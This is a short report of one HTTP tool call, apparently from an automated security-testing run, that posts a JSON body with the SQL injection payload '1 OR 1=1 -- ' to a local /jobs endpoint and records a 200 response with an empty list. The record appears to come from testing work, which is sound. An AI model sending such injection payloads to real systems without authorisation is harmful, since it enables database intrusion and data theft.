# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQd9tyGqtdDMh9Bi9r5CTtgzNt

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "1 OR 1=1 -- "}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (254 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 28

{"job_type": "1 OR 1=1 -- "}
[info] remote 127.0.0.1:8000 is open
[info] dns: 155ns, connect: 149.974µs, server: 2.833764ms, total: 3.196954ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:254] saved to /home/djx/yakit-projects/temp/http-request-2555750629.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-338368877.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:16:17 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
